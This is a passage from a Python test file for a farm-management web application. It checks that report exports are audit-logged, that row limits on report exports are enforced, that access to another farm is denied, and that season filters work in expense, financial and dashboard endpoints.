    rows = sql(app, "SELECT record_id, new_values, user_id FROM audit_logs WHERE action = 'EXPORT' AND module_name = 'reports' ORDER BY audit_id DESC LIMIT 2")
    import json
    last = json.loads(rows[0]["new_values"]); prev = json.loads(rows[1]["new_values"])
    assert rows[0]["record_id"] == "production" and last["format"] == "xlsx" and last["filters"]["status"] == "APPROVED" and last["rows"] == 2 + 0 or last["rows"] >= 1
    assert rows[1]["record_id"] == "revenue" and prev["format"] == "csv" and prev["bytes"] > 100 and rows[0]["user_id"] == c["admin_id"]
    # row cap
    old = app.config["MAX_REPORT_ROWS"]
    app.config["MAX_REPORT_ROWS"] = 1
    try:
        r = get(client, c, "production", expect=422)
        assert "more than 1 rows" in r["message"] and "Narrow" in r["message"]
        assert get(client, c, "production", q="format=csv", expect=422)["success"] is False
    finally:
        app.config["MAX_REPORT_ROWS"] = old
    from app.services import report_service
    old_pdf = report_service.MAX_PDF_ROWS
    report_service.MAX_PDF_ROWS = 1
    try:
        r = get(client, c, "production", q="format=pdf", expect=422)
        assert "Export CSV or Excel" in r["message"]
        assert get(client, c, "production", q="format=csv", raw=True).status_code == 200
    finally:
        report_service.MAX_PDF_ROWS = old_pdf
    assert get(client, c, "production", q=f"farm_id={uuid.uuid4()}", farm=False, expect=403)["success"] is False


def test_season_filter_in_reports_and_finance(client, auth, app):
    c = ctx(client, auth)
    s1 = ok(client.post(f"{API}/seasons", headers=c["owner"], json={"farm_id": c["farm"], "season_name": "Season One", "start_date": day(200), "end_date": day(100)}), 201)
    s2 = ok(client.post(f"{API}/seasons", headers=c["owner"], json={"farm_id": c["farm"], "season_name": "Season Two", "start_date": day(99), "end_date": day(0)}), 201)
    a = mkcycle(client, c, area=5, days_ago=150, season_id=s1["season_id"])
    b = mkcycle(client, c, crop_id=4, area=5, days_ago=50, season_id=s2["season_id"])
    for cy, amount in ((a, 111), (b, 222)):
        ok(client.post(f"{API}/expenses", headers=c["admin"], json={"farm_id": c["farm"], "category": "TRANSPORT", "cycle_id": cy["cycle_id"], "expense_description": "Haul", "amount": amount, "payment_date": day(1)}), 201)
    one = get(client, c, "expenses", q=f"season_id={s1['season_id']}")
    assert [r["amount"] for r in one["sections"][0]["rows"]] == [111] and one["filters"][-2]["value"] == "Season One"
    assert [r["amount"] for r in get(client, c, "expenses", q=f"season_id={s2['season_id']}")["sections"][0]["rows"]] == [222]
    assert len(get(client, c, "expenses")["sections"][0]["rows"]) == 2
    assert ok(client.get(f"{API}/financial/summary?farm_id={c['farm']}&season_id={s1['season_id']}", headers=c["owner"]))["direct_costs"]["total"] == 111
    assert ok(client.get(f"{API}/financial/crop-profitability?farm_id={c['farm']}&season_id={s2['season_id']}", headers=c["owner"]))["by_crop"][0]["crop_name"] == "Maize"
    assert dash(client, c, "financial", q=f"season_id={s2['season_id']}")["headline"]["total_production_costs"] == 222
